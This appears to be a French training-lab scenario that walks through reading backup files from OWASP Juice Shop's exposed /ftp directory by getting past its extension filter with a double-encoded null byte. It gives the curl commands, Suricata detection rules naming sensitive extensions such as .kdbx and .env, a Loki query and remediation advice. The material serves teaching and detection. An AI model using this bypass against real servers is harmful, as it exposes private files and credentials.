# Scénario 06 : fichiers sensibles exposés et contournement de filtre

| | |
|---|---|
| **Tactique MITRE ATT&CK** | Discovery (TA0007) / Collection (TA0009) |
| **Technique** | [T1083 - File and Directory Discovery](https://attack.mitre.org/techniques/T1083/) |
| **Faiblesse** | CWE-538 (fichier exposé), CWE-158 (octet nul), OWASP Top 10 A01 |
| **Attaquant** | `kali` (10.10.10.10) |
| **Cible** | Juice Shop (10.10.20.11:3000), répertoire `/ftp` |
| **Détection** | Suricata (`1060001`, `1060002`) |
| **Profil** | `light` |

## Objectif

Juice Shop expose un répertoire `/ftp` listable, avec des documents internes et des sauvegardes. Un filtre n'autorise que les `.md` et `.pdf`, mais il se contourne avec un **octet nul encodé** : le filtre voit `.md`, le système de fichiers s'arrête au `%00`.

## Attaque

```bash
# 1. Lister le répertoire
docker exec adlab-kali curl -s http://10.10.20.11:3000/ftp/ | grep -o 'href="[^"]*"'

# 2. Tentative directe sur une sauvegarde : refusée (403)
docker exec adlab-kali curl -s -o /dev/null -w '%{http_code}\n' http://10.10.20.11:3000/ftp/package.json.bak

# 3. Contournement par octet nul double encodé : accepté (200)
docker exec adlab-kali curl -s http://10.10.20.11:3000/ftp/package.json.bak%2500.md | head
```

`%2500` est décodé une première fois en `%00` par le serveur web, puis une seconde fois en octet nul par l'application.

## Ce que la détection doit voir

| Source | Indicateur | Remarque |
|---|---|---|
| Suricata | `%00` ou `%2500` dans l'URI **brute** | Jamais légitime dans une URL |
| Suricata | Accès à une extension sensible (`.bak`, `.kdbx`, `.sql`, `.env`…) | |
| Logs Juice Shop | **Rien** | Juice Shop ne journalise que ses routes d'API (`/rest`, `/api`) |

Ce scénario montre un **angle mort** : sans l'IDS réseau, cette exfiltration ne laisse aucune trace dans les logs applicatifs du lab.

## Règles Suricata

```
alert http $EXTERNAL_NET any -> $HOME_NET any (msg:"LAB WEB octet nul encode dans l'URI"; flow:established,to_server; http.uri.raw; pcre:"/%(25)?00/"; classtype:web-application-attack; sid:1060001; rev:1;)
alert http $EXTERNAL_NET any -> $HOME_NET any (msg:"LAB WEB acces a un fichier sensible (.bak, .kdbx, .sql...)"; flow:established,to_server; http.uri; pcre:"/\.(bak|old|orig|kdbx|sql|env)\b/i"; classtype:attempted-recon; sid:1060002; rev:1;)
```

- `http.uri.raw` : l'URI **telle qu'envoyée**, sans normalisation. Indispensable ici : on cherche justement l'encodage.
- `http.uri` (normalisée) pour les extensions : peu importe comment elles sont encodées.

## Requête LogQL

```logql
# Alertes du scénario dans Loki (les logs applicatifs sont muets)
{job="suricata", event_type="alert"} | json | alert_signature_id=~"106000[12]"
```

## Remédiation

1. **Ne jamais servir de répertoire listable** ni de sauvegardes depuis la racine web.
2. **Liste blanche stricte** des fichiers téléchargeables, plutôt qu'un filtre sur l'extension.
3. **Rejeter toute URL contenant un octet nul** et ne décoder qu'une seule fois.
4. **Journaliser toutes les requêtes** au niveau du reverse proxy, pas seulement celles de l'API.

## Limites de la détection

- La liste d'extensions sensibles est forcément incomplète (`.swp`, `.zip`, `.tar.gz`, `~`…).
- `.bak` dans un nom légitime (`/blog/bakery`) ne déclenche pas grâce à `\b`, mais `/backup.old.html` déclencherait.
- En HTTPS sans terminaison TLS, l'IDS ne voit plus l'URI.
